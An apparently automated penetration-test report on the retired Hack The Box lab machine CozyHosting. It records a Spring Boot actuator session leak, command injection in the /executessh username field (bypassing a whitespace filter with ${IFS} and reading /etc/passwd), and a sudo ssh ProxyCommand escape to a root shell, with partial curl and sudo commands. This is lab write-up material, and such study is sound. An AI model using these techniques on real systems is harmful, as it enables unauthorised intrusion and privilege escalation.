# CozyHosting (HTB machine 559)

- **Difficulty** 32 (Easy), Linux
- **Started** 2026-11-26T22:31:02Z, IP `10.129.229.88`
- **ArTeX task** 75
- **User flag** `2cdd03c3ecd74b55e84d30e65c7f87dd` — accepted
- **Root flag** `f3fda14cb24e68f6d563db581a74f1b4` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 67 blobs referencing `10.129.229.88`.
- ArTeX task `75`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Authenticated (via actuator-leaked session) OS command injection in POST /executessh username parameter executes arbitrary shell commands as the app service … (finding #147, `OS Command Injection`)
  - **high** — User josh can sudo /usr/bin/ssh without restriction, enabling GTFOBins ProxyCommand execution as root and disclosure of root.txt on CozyHosting. (finding #148, `Privilege Escalation (sudo misconfiguration)`)

## Evidence-backed expansion

### Enumeration

- Host 10.129.229.88 (Ubuntu 22.04.3, kernel 5.15.0-82), vhost cozyhosting.htb. (finding #147)
- Endpoint POST /executessh, parameters host (any value reaching the ssh invocation) and username (injection sink). (finding #147)
- cloudhosting-0.0.1.jar (Spring Boot), running as app uid 1001. (finding #147)
- Enabling weakness on the same host: GET /actuator/sessions is reachable without authentication and returns live session IDs (e.g. {"<hex omitted>":"kanderson"}), so /admin and /executessh are effectively public. … (finding #147)
- Local PostgreSQL cozyhosting database reachable on localhost:5432 with the JAR-bundled credentials. (finding #147)
- Host: 10.129.229.88 / cozyhosting.htb (assets 924, 929) — Ubuntu 22.04.3 LTS, kernel 5.15.0-82-generic x86_64. (finding #148)
- Account: local user josh (uid=1003(josh) gid=1003(josh)), password <password omitted> (recovered from the postgres users table bcrypt hash <hash omitted>). (finding #148)
- Misconfigured component: /etc/sudoers(.d) entry (root) /usr/bin/ssh *; affected binary /usr/bin/ssh (OpenSSH on Ubuntu 22.04). (finding #148)
- Precondition / dependency chain (see finding #147): Spring Boot actuator session leak → /admin command injection as app → application.properties postgres password <password omitted> → users table hash dump → bcrypt crack to <password omitted> → SSH as josh. (finding #148)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #147 (critical, `OS Command Injection`) — Authenticated (via actuator-leaked session) OS command injection in POST /executessh username parameter executes arbitrary shell commands as the app service user (uid=1001) on …**
- **Attack path:** The CozyHosting Spring Boot application (cloudhosting-0.0.1.jar, fronted by nginx 1.18.0 on cozyhosting.htb / 10.129.229.88) concatenates the user-supplied username form field of POST /executessh into a shell command. Its only defense is a whitespace blacklist ("Username can't contain whitespaces!"), which is bypassed with ${IFS}, giving command-substitution OS command injection as the application service account uid=1001(app).
- **Reproduction / commands:** (1) Map the vhost and browse: echo "10.129.229.88 cozyhosting.htb" >> /etc/hosts curl --noproxy '*' -s http://cozyhosting.htb/actuator (2) Steal an authenticated session from the unauthenticated actuator endpoint: curl --noproxy '*' -s http://cozyhosting.htb/actuator/sessions # -> {"<hex omitted>":"kanderson"} S='<hex omitted>' curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' -b "JSESSIONID=$S" … (3) Confirm command substitution by timing (needs a space, hence ${IFS}): time curl --noproxy '*' -s -o /dev/null -b "JSESSIONID=$S" \ http://cozyhosting.htb/executessh # ~0.27 s time curl --noproxy '*' -s -o /dev/null -b "JSESSIONID=$S" \ http://cozyhosting.htb/executessh … (4) Exfiltrate command output through the redirect error parameter (stderr is echoed into Location: ...?error=): curl --noproxy '*' -s -i -b "JSESSIONID=$S" \ http://cozyhosting.htb/executessh | grep -i '^Location:' # -> Location …

**Finding #148 (high, `Privilege Escalation (sudo misconfiguration)`) — User josh can sudo /usr/bin/ssh without restriction, enabling GTFOBins ProxyCommand execution as root and disclosure of root.txt on CozyHosting.**
- **Attack path:** The local Unix account josh on CozyHosting (10.129.229.88, cozyhosting.htb) is granted unrestricted sudo execution of /usr/bin/ssh as root — the sudoers rule is (root) /usr/bin/ssh *. Because ssh(1) executes -o ProxyCommand=... / -o LocalCommand=... through /bin/sh before any network authentication, this is the canonical GTFOBins sudo escape: josh can run arbitrary commands as root, and did so to read /root/root.txt.
- **Reproduction / commands:** (1) Confirm the sudo grant: echo <password omitted> | sudo -S -l 2>&1 Expected: User josh may run the following commands on localhost: / (root) /usr/bin/ssh *. (2) Confirm the baseline: josh cannot read root's file, and su root fails with the same password: <redacted> /root/root.txt # cat: /root/root.txt: Permission denied su - root # Password: <redacted> -> su: Authentication failure (3) Exploit the sudo-ssh GTFOBins primitive — run a root shell command via ProxyCommand, stage the flag, then read it as josh: echo <password omitted> | sudo -S /usr/bin/ssh \ Expected output: <hex omitted> (root flag). The chmod 644 succeeds only because the shell runs as … (4) (Optional, full root shell) replace the payload with -o ProxyCommand='/bin/sh -i' or /bin/bash -c 'id' to obtain uid=0(root) command execution.

### Privilege escalation

- **Finding #148 (high) — User josh can sudo /usr/bin/ssh without restriction, enabling GTFOBins ProxyCommand execution as root and disclosure of root.txt on CozyHosting.:** The local Unix account josh on CozyHosting (10.129.229.88, cozyhosting.htb) is granted unrestricted sudo execution of /usr/bin/ssh as root — the sudoers rule is (root) /usr/bin/ssh *. Because ssh(1) executes -o ProxyCommand=... / -o LocalCommand=... through /bin/sh before any network authentication, this is the canonical GTFOBins sudo escape: josh can run arbitrary commands as root, and did so to read /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 559).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=75` has status `done`, completed `2026-11-26T22:38:46.732675+00:00`.
- Findings recorded for this task: 2 (finding IDs #147, #148).
- Measured impact recorded in finding reports: #147: Command execution confirmed by output exfiltration: 3 of 3 output-bearing payloads returned target output in the Location error parameter (echo PWNEDMARK, id, cat /etc/passwd), verified live (work#2 step 34250). Timing oracle: 5.304 s vs 0.273 s baseline (≈19.4×) for … | #148: sudoers rule count for josh: 1 of 1 listed rule is the root wildcard (root) /usr/bin/ssh * — there is no restriction to a host, user, port, or sub-command. Escalation attempts: 1 of 1 GTFOBins payloads tried succeeded on the first execution — ProxyCommand ran as root …

### Source references

- Queue entry: `notes/queue.json` (id 559, slug `cozyhosting-559`, state `solved`, retired `true`).
- Task record: `data/tasks/75/` (4 files; task name `HTB CozyHosting (10.129.229.88)`).
- Local ARTEX task DB findings: #147, #148.
- Captured transcripts: `data/transcripts/conv-148.jsonl`, `data/transcripts/conv-149.jsonl`, `data/transcripts/exp75-planner.jsonl`, `data/transcripts/exp75-worker-i969.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 67 blobs referencing `10.129.229.88`.
- Historical ARTEX run log: `.work/logs/box-559.log` (main checkout).
